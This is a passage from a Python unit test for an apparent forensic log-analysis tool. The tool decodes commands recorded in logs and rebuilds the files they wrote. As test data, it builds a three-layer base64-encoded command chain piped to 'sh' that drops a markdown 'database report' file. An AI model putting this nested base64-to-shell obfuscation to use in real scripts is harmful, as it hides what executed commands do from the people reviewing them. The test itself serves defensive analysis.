            return base64.b64encode(s.encode("utf-8")).decode("ascii")

        md_body = "# 数据库报告\n敏感内容\n"
        l3_cmd = f"printf '%s' '{_b64(md_body)}' | base64 -d > /test.md"
        l2_cmd = f"echo '{_b64(l3_cmd)}' | base64 -d | sh"
        outer = f"echo '{_b64(l2_cmd)}' | base64 -d | sh"

        with tempfile.TemporaryDirectory(prefix="mh_db_zh_rb_") as tmp:
            db_p = os.path.join(tmp, "zh.db")
            with trace_db.TraceGraphDB(db_p) as db:
                # Insert event directly with empty decoded_text (simulates pre-existing DB)
                db.conn.execute(
                    """
                    INSERT INTO events (fingerprint, ts, ts_epoch, host, source, file, line_no, text, decoded_text, manual, notes)
                    VALUES (?, ?, ?, ?, ?, ?, ?, ?, '', 0, '')
                    """,
                    ("fp_zh_1", "2026-12-13 10:00:00", 1797156000.0, "web01", "binlog", "bl.log", 1, outer),
                )
                db.conn.commit()

                rfiles = db.list_rebuilt_files(hosts=["web01"])
                self.assertEqual(len(rfiles), 1, rfiles)
                self.assertEqual(rfiles[0]["path"], "/test.md")
                self.assertFalse(rfiles[0]["is_binary"])
                self.assertIn("数据库报告", rfiles[0]["preview"])

                out_dir = os.path.join(tmp, "out")
                exp = db.export_rebuilt_files(out_dir, hosts=["web01"])
                self.assertEqual(exp["count"], 1)
                with open(os.path.join(out_dir, exp["files"][0]["exported_path"]), "r", encoding="utf-8") as fh:
                    self.assertEqual(fh.read(), md_body)


if __name__ == "__main__":
    unittest.main()
